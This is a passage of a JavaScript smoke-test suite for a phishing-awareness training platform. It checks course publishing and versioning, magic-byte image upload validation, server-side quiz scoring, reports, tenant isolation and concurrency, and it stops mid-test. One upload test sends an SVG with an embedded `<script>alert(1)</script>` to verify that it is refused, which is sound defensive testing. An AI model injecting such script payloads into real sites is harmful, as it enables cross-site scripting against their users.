  assert(publish1.body.status === 'PUBLISHED' && publish1.body.versionNumber === 1, 'the training is now PUBLISHED, and the version that was published is v1');
  const versionsAfterPublish = await api(`/trainings/${trainingId}/versions`, {}, A);
  assert(versionsAfterPublish.body.length === 2, 'a second version now exists');
  assert(versionsAfterPublish.body.find((v) => v.versionNumber === 1).state === 'PUBLISHED', 'v1 is PUBLISHED');
  assert(versionsAfterPublish.body.find((v) => v.versionNumber === 2).state === 'DRAFT', 'v2 is the new editable DRAFT');

  const contentAfterPublish = await api(`/trainings/${trainingId}/content`, {}, A);
  assert(contentAfterPublish.body.revision === 0, 'the new draft (v2) starts at revision 0, distinct from the row that reached revision 1 before publishing');
  assert(contentAfterPublish.body.content.sections[0].items[0].content === richContent, 'v2 is a faithful copy of what was just published (the sanitized slide content survives the publish/copy step)');

  // --- editing v2 after publish never mutates the now-immutable v1 ---
  const editV2 = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [] } }) }, A);
  assert(editV2.status === 200 && editV2.body.content.sections.length === 0, 'v2 (the current draft) can be freely edited after publish');
  const v1 = versionsAfterPublish.body.find((v) => v.versionNumber === 1);
  const publishedContent = await api(`/trainings/${trainingId}/versions/${v1.id}`, {}, A);
  assert(publishedContent.status === 200 && publishedContent.body.state === 'PUBLISHED' && publishedContent.body.content.sections[0].items[0].content === richContent, "the published v1's content is read straight back, completely unaffected by editing v2 — no route ever writes to a PUBLISHED row");
  assert((await api(`/trainings/${trainingId}/versions/${v1.id}`, {}, B)).status === 404, "org B cannot read a specific version of org A's course either");
  assert((await api(`/trainings/${trainingId}/versions/00000000-0000-4000-8000-000000000000`, {}, A)).status === 404, 'an unknown version id on this training is a clean 404');

  // --- republishing supersedes v2 to PUBLISHED and archives v1 (never two PUBLISHED rows at once) ---
  await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 1, content: validContent() }) }, A);
  const publish2 = await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A);
  assert(publish2.body.versionNumber === 2, 'the second publish promotes v2');
  const versionsAfterRepublish = await api(`/trainings/${trainingId}/versions`, {}, A);
  const byState = versionsAfterRepublish.body.reduce((acc, v) => ({ ...acc, [v.state]: (acc[v.state] ?? 0) + 1 }), {});
  assert(byState.PUBLISHED === 1 && byState.DRAFT === 1 && (byState.ARCHIVED ?? 0) === 1, 'exactly one PUBLISHED, one DRAFT, and the superseded v1 is ARCHIVED');
  assert(versionsAfterRepublish.body.find((v) => v.versionNumber === 1).state === 'ARCHIVED', 'v1 specifically is the archived one');

  // --- a just-added, still-blank question is a valid DRAFT (autosave must not fail) but cannot be published ---
  const blankQuestion = { version: 1, objectives: [], sections: [{ id: 's', title: '', items: [{ id: 'q', type: 'QUESTION', kind: 'SINGLE', prompt: '', description: '', options: [{ id: 'a', text: '' }, { id: 'b', text: '' }], correctOptionIds: [], explanationCorrect: '', explanationIncorrect: '' }] }] };
  const currentRevision = (await api(`/trainings/${trainingId}/content`, {}, A)).body.revision;
  const blankSaved = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: currentRevision, content: blankQuestion }) }, A);
  assert(blankSaved.status === 200, `a blank question autosaves as a draft (got ${blankSaved.status})`);
  const blankPublish = await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A);
  assert(blankPublish.status === 400 && /intitulé/.test(JSON.stringify(blankPublish.body)), `but publishing it is blocked with a clear reason (got ${blankPublish.status})`);
  const restored = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: blankSaved.body.revision, content: validContent() }) }, A);
  assert(restored.status === 200, 'the draft can be put back to complete content afterwards');
  // NOTE: the archive step below hard-codes revision 3 for its "can no longer be autosaved" check; any revision is refused (409) once archived.

  // --- archiving the training itself locks its studio: no further content edits or publishing ---
  await api(`/trainings/${trainingId}`, { method: 'DELETE' }, A);
  assert((await api(`/trainings/${trainingId}/content`, {}, A)).status === 200, 'an archived training’s content remains readable (history)');
  assert((await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 3, content: validContent() }) }, A)).status === 409, 'but can no longer be autosaved');
  assert((await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A)).status === 409, 'nor published again');
}

async function testCourseStudioImageUpload(orgA, orgB) {
  console.log('\nCourse Studio: image upload (real files, magic-byte validation, tenant isolation, RBAC)');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const PNG = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(256, 7)]);

  const created = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Studio upload ${stamp}` }) }, A);
  const trainingId = created.body.id;

  assert((await apiUploadFile(`/trainings/${trainingId}/images`, PNG, 'cover.png', 'image/png')).status === 401, 'uploading an image requires authentication');

  const ok = await apiUploadFile(`/trainings/${trainingId}/images`, PNG, 'cover.png', 'image/png', A);
  assert(ok.status === 201 || ok.status === 200, `a real PNG is accepted (got ${ok.status}, ${JSON.stringify(ok.body)})`);
  assert(typeof ok.body.url === 'string' && ok.body.url.startsWith('/uploads/course-images/'), `the response is a same-origin path under /uploads/course-images/ (got ${ok.body.url})`);

  // The uploaded image is actually retrievable at the URL it returned — not just accepted and discarded.
  const fetched = await fetch(`${PUBLIC_URL}${ok.body.url}`);
  assert(fetched.status === 200 && fetched.headers.get('content-type')?.startsWith('image/png'), `the returned URL serves the file back as image/png (got ${fetched.status}, ${fetched.headers.get('content-type')})`);

  // Whatever the client claims (filename/mimetype), only the bytes decide the format — a text file dressed up as a PNG is refused.
  const disguised = await apiUploadFile(`/trainings/${trainingId}/images`, Buffer.from('not an image at all'), 'cover.png', 'image/png', A);
  assert(disguised.status === 400, `content that isn't really an image is refused regardless of its declared name/type (got ${disguised.status})`);

  const svg = await apiUploadFile(`/trainings/${trainingId}/images`, Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'), 'x.svg', 'image/svg+xml', A);
  assert(svg.status === 400, 'SVG is refused outright (script/external references), same rule as the organisation logo');

  // --- tenant isolation (IDOR/BOLA): org B cannot attach a file to org A's course, and never sees org A's uploaded file path ---
  assert((await apiUploadFile(`/trainings/${trainingId}/images`, PNG, 'cover.png', 'image/png', B)).status === 404, "org B cannot upload into org A's course");
  const crossFetch = await fetch(`${PUBLIC_URL}${ok.body.url}`, { headers: { Authorization: `Bearer ${B}` } });
  assert(crossFetch.status === 200, 'the file itself is served by an unguessable UUID path, not gated per-request (documented trade-off: possession of the exact URL is what controls access, same as every other re-hosted asset in this app)');

  // --- RBAC: an ANALYST cannot upload ---
  const analystEmail = `studio-upload-analyst-${stamp}@example.com`;
  await createMember({ firstName: 'Stu', lastName: 'Dio', email: analystEmail, password: 'Password123!', role: 'ANALYST' }, A);
  const analyst = await login(analystEmail, 'Password123!');
  assert((await apiUploadFile(`/trainings/${trainingId}/images`, PNG, 'cover.png', 'image/png', analyst.accessToken)).status === 403, 'an ANALYST cannot upload an image');

  // --- archiving locks uploads too, same as content edits ---
  await api(`/trainings/${trainingId}`, { method: 'DELETE' }, A);
  assert((await apiUploadFile(`/trainings/${trainingId}/images`, PNG, 'cover.png', 'image/png', A)).status === 409, 'an archived training can no longer receive uploaded images');

  // --- the uploaded URL is accepted end-to-end when embedded in a slide's rich content ---
  const created2 = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Studio upload embed ${stamp}` }) }, A);
  const trainingId2 = created2.body.id;
  const uploaded2 = await apiUploadFile(`/trainings/${trainingId2}/images`, PNG, 'slide.png', 'image/png', A);
  const embedded = await api(`/trainings/${trainingId2}/content`, {
    method: 'PATCH',
    body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's', title: 'x', items: [{ id: 'i', type: 'SLIDE', title: 'x', content: `<p><img src="${PUBLIC_URL}${uploaded2.body.url}" alt=""></p>` }] }] } }),
  }, A);
  assert(embedded.status === 200 && embedded.body.content.sections[0].items[0].content.includes(uploaded2.body.url), `an uploaded image's URL survives the slide content sanitizer (got ${JSON.stringify(embedded.body)})`);
}

async function testCourseLearning(orgA, orgB) {
  console.log('\nCourse learning: assignment, server-side scoring, attempts, reports, isolation, RBAC');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const analyst = await login('analyst@humely.io', 'password');

  const mkEmployee = async (token, first, last) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `${first.toLowerCase()}-${stamp}@example.com`, firstName: first, lastName: last }) }, token)).body;
  const alice = await mkEmployee(A, 'Alice', 'Martin');
  const bob = await mkEmployee(A, 'Bob', 'Durand');
  const outsider = await mkEmployee(B, 'Olga', 'Other');
  const carol = await mkEmployee(A, 'Carol', 'Sansdevoir');

  const content = {
    version: 1, objectives: ['Reconnaître un lien suspect'],
    sections: [{ id: 'sec', title: '', items: [
      { id: 'sl', type: 'SLIDE', title: 'Intro', content: '<p>Bienvenue</p>' },
      { id: 'q1', type: 'QUESTION', kind: 'SINGLE', prompt: 'Que faire ?', description: '', options: [{ id: 'a', text: 'Signaler' }, { id: 'b', text: 'Cliquer' }], correctOptionIds: ['a'], explanationCorrect: 'SECRET-BRAVO', explanationIncorrect: 'SECRET-RATE' },
      { id: 'q2', type: 'QUESTION', kind: 'MULTIPLE', prompt: 'Signes ?', description: '', options: [{ id: 'a', text: 'Urgence' }, { id: 'b', text: 'Orthographe soignée' }, { id: 'c', text: 'Domaine étrange' }], correctOptionIds: ['a', 'c'], explanationCorrect: 'OK2', explanationIncorrect: 'KO2' },
    ] }],
  };
  const draft = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Scoring ${stamp}` }) }, A);
  const trainingId = draft.body.id;

  // --- not assignable until published ---
  const early = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [alice.id] }) }, A);
  assert(early.status === 400, `an unpublished course cannot be assigned (got ${early.status})`);
  const saved = await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content }) }, A);
  assert(saved.status === 200, 'course content saved');
  const published = await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A);
  assert(published.status === 200 || published.status === 201, `course published (got ${published.status})`);

  // --- assignment: tenant + RBAC + idempotence ---
  assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [alice.id] }) }, analyst.accessToken)).status === 403, 'an ANALYST cannot assign a course');
  assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [outsider.id] }) }, B)).status === 404, 'another organization cannot assign my course');
  assert((await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [alice.id], extra: 'x' }) }, A)).status === 400, 'unknown fields are rejected');
  const assigned = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [alice.id, bob.id, outsider.id] }) }, A);
  assert(assigned.status === 201 && assigned.body.created.length === 2, `assigning creates one link per PERSON OF MY ORGANIZATION only — the other organization's employee id is dropped (got ${assigned.body?.created?.length})`);
  assert(assigned.body.created.every((c) => c.path.startsWith('/cours/') && c.path.length > 30), 'each link is an unguessable secret path');
  const again = await api('/training-assignments', { method: 'POST', body: JSON.stringify({ trainingId, employeeIds: [alice.id, bob.id] }) }, A);
  assert(again.body.created.length === 0 && again.body.alreadyAssigned === 2, 'assigning again never duplicates an assignment');
  const tokenOf = (id) => assigned.body.created.find((c) => c.employeeId === id).path.replace('/cours/', '');
  const aliceToken = tokenOf(alice.id);
  const bobToken = tokenOf(bob.id);

  // --- what the learner receives: never an answer ---
  const player = await api(`/public/course/${aliceToken}`);
  const raw = JSON.stringify(player.body);
  assert(player.status === 200 && player.body.questionCount === 2 && player.body.title === `Scoring ${stamp}`, 'the learner gets the course and its question count');
  assert(!raw.includes('correctOptionIds') && !raw.includes('SECRET-BRAVO') && !raw.includes('SECRET-RATE') && !raw.includes('KO2'), 'the course sent to a learner contains NO correct answer and NO explanation');
  assert(!raw.includes('alice') && !raw.includes('Alice') && !raw.includes('example.com'), 'and no personal data of the person');
  assert((await api('/public/course/not-a-real-token')).status === 404, 'an unknown link is refused');

  // --- the attempt ---
  assert((await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['a'] }) })).status === 409, 'answering before starting an attempt is refused');
  const start = await api(`/public/course/${aliceToken}/start`, { method: 'POST' });
  assert(start.status === 200 && start.body.attemptNumber === 1, 'starting opens attempt 1');
  assert((await api(`/public/course/${aliceToken}/start`, { method: 'POST' })).body.attemptNumber === 1, 'starting again resumes the open attempt instead of creating a new one');
  const wrong = await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['b'] }) });
  assert(wrong.status === 200 && wrong.body.correct === false && wrong.body.correctOptionIds.join() === 'a' && wrong.body.explanation === 'SECRET-RATE', 'a wrong answer is graded on the server and the correction + matching explanation are revealed only now');
  const replay = await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['a'] }) });
  assert(replay.body.correct === false, 'the FIRST answer to a question is the one that counts — a replay cannot fix it');
  const multi = await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q2', optionIds: ['c', 'a'] }) });
  assert(multi.body.correct === true, 'a multiple-choice answer is correct only for the exact set');
  assert((await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'nope', optionIds: ['a'] }) })).status === 400, 'an unknown question is refused');
  assert((await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: 'a' }) })).status === 400, 'a malformed answer is refused');
  assert((await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['a'], score: 100 }) })).status === 400, 'a client can never send a score (unknown field rejected)');
  const resumed = await api(`/public/course/${aliceToken}`);
  assert(Object.keys(resumed.body.attempt.answered).length === 2, 'reloading the page resumes the open attempt with what was answered');

  const done1 = await api(`/public/course/${aliceToken}/complete`, { method: 'POST' });
  assert(done1.status === 200 && done1.body.score === 50 && done1.body.correctCount === 1 && done1.body.questionCount === 2, `attempt 1 scores 1/2 = 50% (got ${JSON.stringify(done1.body)})`);
  assert(done1.body.reward?.awards.some((a) => a.eventType === 'TRAINING_COMPLETED' && a.xp === 10), `finishing a course rewards +10 XP at once (plus any badge it unlocks), derived by the server (got ${JSON.stringify(done1.body.reward?.awards)})`);
  assert((await api(`/public/course/${aliceToken}/complete`, { method: 'POST' })).status === 409, 'a finished attempt cannot be completed twice');

  // --- retake: best score is kept ---
  assert((await api(`/public/course/${aliceToken}/start`, { method: 'POST' })).body.attemptNumber === 2, 'starting after a completed attempt is a new attempt');
  await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['a'] }) });
  await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q2', optionIds: ['a', 'c'] }) });
  const done2 = await api(`/public/course/${aliceToken}/complete`, { method: 'POST' });
  assert(done2.body.score === 100 && done2.body.bestScore === 100, 'attempt 2 scores 100%');
  assert(done2.body.reward?.xp === 15 && done2.body.reward.awards[0].eventType === 'QUIZ_PASSED', 'a retake that passes the quiz earns the quiz bonus once (the course itself is never paid twice)');
  await api(`/public/course/${aliceToken}/start`, { method: 'POST' });
  // Required questions must be answered before finishing (audit 2026-12-10: the server refuses it, as the player always did).
  assert((await api(`/public/course/${aliceToken}/complete`, { method: 'POST' })).status === 409, 'an attempt cannot be finished with its required questions unanswered');
  await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q1', optionIds: ['b'] }) });
  await api(`/public/course/${aliceToken}/answer`, { method: 'POST', body: JSON.stringify({ questionId: 'q2', optionIds: ['b'] }) });
  const done3 = await api(`/public/course/${aliceToken}/complete`, { method: 'POST' });
  assert(done3.body.reward === null, 'completing again earns nothing more (replay = no reward)');
  assert(done3.body.score === 0 && done3.body.bestScore === 100 && done3.body.status === 'COMPLETED', 'a failed retake scores 0 but never lowers the best score, nor un-completes the course');

  // --- reports ---
  const users = await api('/training-reports/users', {}, A);
  const aliceLine = users.body.find((u) => u.id === alice.id);
  const bobLine = users.body.find((u) => u.id === bob.id);
  assert(aliceLine && aliceLine.assigned === 1 && aliceLine.completedPercent === 100 && aliceLine.startedPercent === 100 && aliceLine.totalRetries === 2 && aliceLine.avgScore === 100, `users report: Alice completed with 2 new attempts and a best score of 100 (got ${JSON.stringify(aliceLine)})`);
  assert(bobLine && bobLine.assigned === 1 && bobLine.startedPercent === 0 && bobLine.completedPercent === 0 && bobLine.avgScore === null, 'users report: Bob was assigned but has not started');
  assert(!users.body.some((u) => u.id === outsider.id), 'users report never lists another organization');
  const carolLine = users.body.find((u) => u.id === carol.id);
  assert(carolLine && carolLine.assigned === 0 && carolLine.startedCount === 0 && carolLine.completedCount === 0 && carolLine.avgScore === null && carolLine.lastActivityAt === null, 'users report lists a person with nothing assigned yet, with zeros (nobody is hidden)');
  assert(aliceLine.startedCount === 1 && aliceLine.completedCount === 1 && typeof aliceLine.lastActivityAt === 'string' && bobLine.lastActivityAt === null, 'counts are exposed next to the percentages, and last activity is set only once something happened');
  const courses = await api('/training-reports/courses', {}, A);
  const courseLine = courses.body.find((c) => c.id === trainingId);
  assert(courseLine && courseLine.assigned === 2 && courseLine.completedPercent === 50 && courseLine.avgScore === 100, 'courses report aggregates per course');
  const detail = await api(`/training-reports/users/${alice.id}`, {}, A);
  assert(detail.status === 200 && detail.body.courses[0].attempts.map((a) => a.score).join() === '50,100,0', 'the person\'s detail lists every attempt with its score');
  const courseDetail = await api(`/training-reports/courses/${trainingId}`, {}, A);
  assert(courseDetail.status === 200 && courseDetail.body.people.length === 2, 'the course detail lists every assigned person');
  assert(detail.body.email === alice.email && detail.body.courses[0].trainingCategory === 'Sécurité générale', 'the person\'s detail carries their e-mail and each course\'s category');
  const userCsv = await fetch(`${API_URL}/training-reports/users/${alice.id}/export.csv`, { headers: { Authorization: `Bearer ${A}` } });
  const userCsvText = await userCsv.text();
  assert(userCsv.status === 200 && userCsvText.includes(`Scoring ${stamp}`) && userCsvText.includes('Catégorie') && userCsvText.includes('Terminé'), 'the person\'s spreadsheet lists their courses with category, status and dates');
  const courseCsv = await fetch(`${API_URL}/training-reports/courses/${trainingId}/export.csv`, { headers: { Authorization: `Bearer ${A}` } });
  assert(courseCsv.status === 200 && (await courseCsv.text()).includes('Alice Martin'), 'the course\'s spreadsheet lists its people');
  assert((await fetch(`${API_URL}/training-reports/users/${alice.id}/export.csv`, { headers: { Authorization: `Bearer ${B}` } })).status === 404, 'another organization cannot export my person\'s results');
  assert((await api('/training-reports/users', {}, analyst.accessToken)).status === 200, 'an ANALYST can read the reports');
  assert((await api(`/training-reports/users/${alice.id}`, {}, B)).status === 404 && (await api(`/training-reports/courses/${trainingId}`, {}, B)).status === 404, 'another organization cannot open my person or my course');
  const bView = (await api('/training-reports/users', {}, B)).body;
  assert(bView.every((u) => u.assigned === 0) && !bView.some((u) => [alice.id, bob.id, carol.id].includes(u.id)), 'and sees none of my people or results');
  const emptyCourse = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Jamais assigné ${stamp}` }) }, A);
  await api(`/trainings/${emptyCourse.body.id}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's', title: '', items: [{ id: 'k', type: 'KEY_POINT', title: 't', body: 'b' }] }] } }) }, A);
  await api(`/trainings/${emptyCourse.body.id}/publish`, { method: 'POST' }, A);
  const coursesAfter = (await api('/training-reports/courses', {}, A)).body;
  assert(coursesAfter.find((c) => c.id === emptyCourse.body.id)?.assigned === 0, 'the courses report lists a published course nobody has been given yet');
  const csv = await fetch(`${API_URL}/training-reports/export.csv?tab=users`, { headers: { Authorization: `Bearer ${A}` } });
  const csvText = await csv.text();
  assert(csv.status === 200 && /text\/csv/.test(csv.headers.get('content-type')) && csvText.includes('Alice Martin') && csvText.includes('Note moyenne'), 'the spreadsheet export works');

  // --- links ---
  const rotated = await api(`/training-assignments/${assigned.body.created.find((c) => c.employeeId === bob.id).assignmentId}/link`, { method: 'POST' }, A);
  assert(rotated.status === 201 && rotated.body.path !== `/cours/${bobToken}`, 'a new link can be generated');
  assert((await api(`/public/course/${bobToken}`)).status === 404 && (await api(`/public${''}/course/${rotated.body.path.replace('/cours/', '')}`)).status === 200, 'the previous link stops working, the new one works');
  assert((await api(`/training-assignments/${assigned.body.created[0].assignmentId}/link`, { method: 'POST' }, B)).status === 404, 'another organization cannot rotate my links');

  // --- GDPR: erasing a person removes their assignments/attempts and kills their link ---
  const erased = await api(`/employees/${alice.id}/erase`, { method: 'POST' }, A);
  assert(erased.status === 200 || erased.status === 201, `an employee can be erased (got ${erased.status})`);
  assert((await api(`/public/course/${aliceToken}`)).status === 404, 'an erased person\'s link stops working');
  assert(!(await api('/training-reports/users', {}, A)).body.some((u) => u.id === alice.id), 'and they disappear from the reports');
}

async function testCourseAssignmentSystem(orgA, orgB) {
  console.log('\nCourse assignment: users + groups combined, preview, de-duplication, unassign, isolation');
  const stamp = Date.now();
  const A = orgA.accessToken;
  const B = orgB.accessToken;
  const analyst = await login('analyst@humely.io', 'password');

  const group = async (token, name) => (await api('/groups', { method: 'POST', body: JSON.stringify({ name: `${name} ${stamp}` }) }, token)).body;
  const person = async (token, first, groupIds = []) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `${first.toLowerCase()}-as-${stamp}@example.com`, firstName: first, lastName: 'Assign', groupIds }) }, token)).body;
  const g1 = await group(A, 'Compta');
  const g2 = await group(A, 'Support');
  const gB = await group(B, 'Autre orga');
  const p1 = await person(A, 'Paul', [g1.id]);
  const p2 = await person(A, 'Pia', [g1.id, g2.id]);
  const p3 = await person(A, 'Pablo', [g2.id]);
  const p4 = await person(A, 'Perle');
  const p5 = await person(A, 'Piotr');
  await person(B, 'Olivia', [gB.id]);

  const course = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Assignation ${stamp}` }) }, A);
  const trainingId = course.body.id;
  await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's', title: '', items: [{ id: 'k', type: 'KEY_POINT', title: 't', body: 'b' }] }] } }) }, A);
  await api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A);
  const body = (extra) => JSON.stringify({ trainingId, ...extra });
  const preview = (extra, token = A) => api('/training-assignments/preview', { method: 'POST', body: body(extra) }, token);

  // --- preview: what "Assigner" would do, merged and de-duplicated ---
  const two = await preview({ groupIds: [g1.id, g2.id] });
  assert(two.status === 201 && two.body.total === 3 && two.body.willCreate === 3, `two groups overlapping on one person count that person once (got ${JSON.stringify(two.body)})`);
  assert(Array.isArray(two.body.sample) && two.body.sample.length === 3 && two.body.sample.every((n) => typeof n === 'string'), 'the preview also names a few of the people who would receive the course');
  const mixed = await preview({ groupIds: [g1.id], employeeIds: [p2.id, p4.id] });
  assert(mixed.body.total === 3, `groups and individually picked people are combined and de-duplicated (got ${mixed.body.total})`);
  const everyone = await preview({ allEmployees: true });
  assert(everyone.body.total >= 5, `"everyone" is resolved by the server (got ${everyone.body.total})`);
  const foreign = await preview({ groupIds: [gB.id] });
  assert(foreign.body.total === 0, 'a group of another organization resolves to nobody');
  assert((await api('/training-assignments', { method: 'POST', body: body({ groupIds: [gB.id] }) }, A)).status === 400, 'and assigning to it is refused');
  assert((await preview({ groupIds: [g1.id] }, analyst.accessToken)).status === 403, 'an ANALYST cannot preview or assign');
  assert((await api('/training-assignments/preview', { method: 'POST', body: body({ allEmployees: 'yes' }) }, A)).status === 400, 'a malformed audience is refused');
  assert((await api('/training-assignments/preview', { method: 'POST', body: JSON.stringify({ trainingId: '00000000-0000-4000-8000-000000000000', allEmployees: true }) }, A)).status === 404, 'an unknown course is a 404');

  // --- assigning users + groups together, then topping up ---
  const first = await api('/training-assignments', { method: 'POST', body: body({ groupIds: [g1.id], employeeIds: [p4.id] }) }, A);
  assert(first.status === 201 && first.body.created.length === 3 && first.body.alreadyAssigned === 0, `a group plus an individual: three people, one link each (got ${first.body.created?.length})`);
  const topUp = await api('/training-assignments', { method: 'POST', body: body({ groupIds: [g1.id, g2.id] }) }, A);
  assert(topUp.body.created.length === 1 && topUp.body.created[0].employeeId === p3.id && topUp.body.alreadyAssigned === 2, 'adding another group only creates the missing person');
  const after = await preview({ groupIds: [g1.id, g2.id] });
  assert(after.body.willCreate === 0 && after.body.alreadyAssigned === 3, 'the preview then reports everybody as already assigned');

  // --- a double click / concurrent request never duplicates ---
  const [r1, r2] = await Promise.all([1, 2].map(() => api('/training-assignments', { method: 'POST', body: body({ employeeIds: [p5.id] }) }, A)));
  assert(r1.body.created.length + r2.body.created.length === 1, `two simultaneous assignments of the same person create exactly one (got ${r1.body.created?.length}+${r2.body.created?.length})`);

  // --- unassign: only someone who has not started ---
  const course1 = (await api(`/training-reports/courses/${trainingId}`, {}, A)).body;
  const rowOf = (id) => course1.people.find((x) => x.employeeId === id);
  assert(course1.people.length === 5, 'the course lists its five assigned people');
  const perleRow = rowOf(p4.id);
  assert((await api(`/training-assignments/${perleRow.assignmentId}`, { method: 'DELETE' }, analyst.accessToken)).status === 403, 'an ANALYST cannot unassign');
  assert((await api(`/training-assignments/${perleRow.assignmentId}`, { method: 'DELETE' }, B)).status === 404, 'another organization cannot unassign');
  const removed = await api(`/training-assignments/${perleRow.assignmentId}`, { method: 'DELETE' }, A);
  assert(removed.status === 200 && removed.body.removed === true, 'someone who has not started can be unassigned');
  assert((await api(`/training-reports/courses/${trainingId}`, {}, A)).body.people.length === 4, 'and disappears from the course');
  const back = await api('/training-assignments', { method: 'POST', body: body({ employeeIds: [p4.id] }) }, A);
  assert(back.body.created.length === 1, 'they can be assigned again afterwards');
  const paulToken = first.body.created.find((c) => c.employeeId === p1.id).path.replace('/cours/', '');
  await api(`/public/course/${paulToken}/start`, { method: 'POST' });
  const paulRow = (await api(`/training-reports/courses/${trainingId}`, {}, A)).body.people.find((x) => x.employeeId === p1.id);
  const refused = await api(`/training-assignments/${paulRow.assignmentId}`, { method: 'DELETE' }, A);
  assert(refused.status === 409, `someone who already started cannot be unassigned — their results are kept (got ${refused.status})`);
  assert((await api(`/training-assignments/00000000-0000-4000-8000-000000000000`, { method: 'DELETE' }, A)).status === 404, 'an unknown assignment is a 404');
}

/** TrainingService and CourseLearningService (publish/assign/start/complete) have zero Jest coverage — they import
 * @nestjs/common, which this repo's Jest config cannot load at all (confirmed directly: even a one-line `import {
 * TrainingService } from './training.service'` in a .spec.ts fails with "Must use import to load ES Module", the
 * same ESM-only-package wall documented elsewhere in this file for sanitize-html). smoke.mjs — a real server, real
 * Postgres, genuinely concurrent fetches — is therefore the only place these four transitions can be exercised
 * under TRUE concurrency (`Promise.all`, not sequential calls that merely happen one after another). */
async function testCourseConcurrency(orgA) {
  console.log('\nCourse concurrency: publish/assign/start/complete under genuinely simultaneous requests');
  const stamp = Date.now();
  const A = orgA.accessToken;

  // --- two simultaneous publish requests on the same draft: exactly one succeeds, the other is refused as a
  // conflict, and the database never ends up with two PUBLISHED versions of the same course ---
  const toPublish = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Concurrency publish ${stamp}` }) }, A);
  const trainingId = toPublish.body.id;
  await api(`/trainings/${trainingId}/content`, { method: 'PATCH', body: JSON.stringify({ revision: 0, content: { version: 1, objectives: [], sections: [{ id: 's', title: '', items: [{ id: 'k', type: 'KEY_POINT', title: 'Point', body: 'Contenu' }] }] } }) }, A);
  const [pub1, pub2] = await Promise.all([1, 2].map(() => api(`/trainings/${trainingId}/publish`, { method: 'POST' }, A)));
  assert([pub1.status, pub2.status].includes(409), `of two simultaneous publish requests on the same draft, exactly one is refused as a conflict (got ${pub1.status}, ${pub2.status})`);
  assert([pub1.status, pub2.status].some((s) => s === 200 || s === 201), 'and the other one genuinely succeeds — the race never leaves the course unpublished');
  const versions = await api(`/trainings/${trainingId}/versions`, {}, A);
  assert(versions.body.filter((v) => v.state === 'PUBLISHED').length === 1, 'exactly one PUBLISHED version exists afterward, never two');

  // --- the same employee reached by two DIFFERENT campaigns that both link the same already-published course:
  // clicking both tracking links at the EXACT same time (not one after another) must never crash either click,
  // regardless of how many assignment rows end up existing for that (course, person) pair ---
  const smtp = await startMockSmtp();
  await api('/settings/smtp', { method: 'PUT', body: JSON.stringify({ host: '127.0.0.1', port: smtp.port, encryption: 'NONE', username: 'mailer', password: 'secret-pass', fromEmail: 'concurrency@test.fr', fromName: 'Concurrency Test' }) }, A);
  const scenarioId = (await api('/scenarios', {}, A)).body[0]?.id;
  const victim = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `concurrency-victim-${stamp}@example.com`, firstName: 'Conc', lastName: 'Urrency' }) }, A);
  const sharedCampaignBody = (name) => JSON.stringify({ name, objective: 'RAISE_AWARENESS', scenarioId, trainingId, employeeIds: [victim.body.id] });
  const campaignX = await api('/campaigns', { method: 'POST', body: sharedCampaignBody(`Concurrency X ${stamp}`) }, A);
  const campaignY = await api('/campaigns', { method: 'POST', body: sharedCampaignBody(`Concurrency Y ${stamp}`) }, A);
  const [launchX, launchY] = await Promise.all([
    api(`/campaigns/${campaignX.body.id}/launch`, { method: 'POST' }, A),
    api(`/campaigns/${campaignY.body.id}/launch`, { method: 'POST' }, A),
  ]);
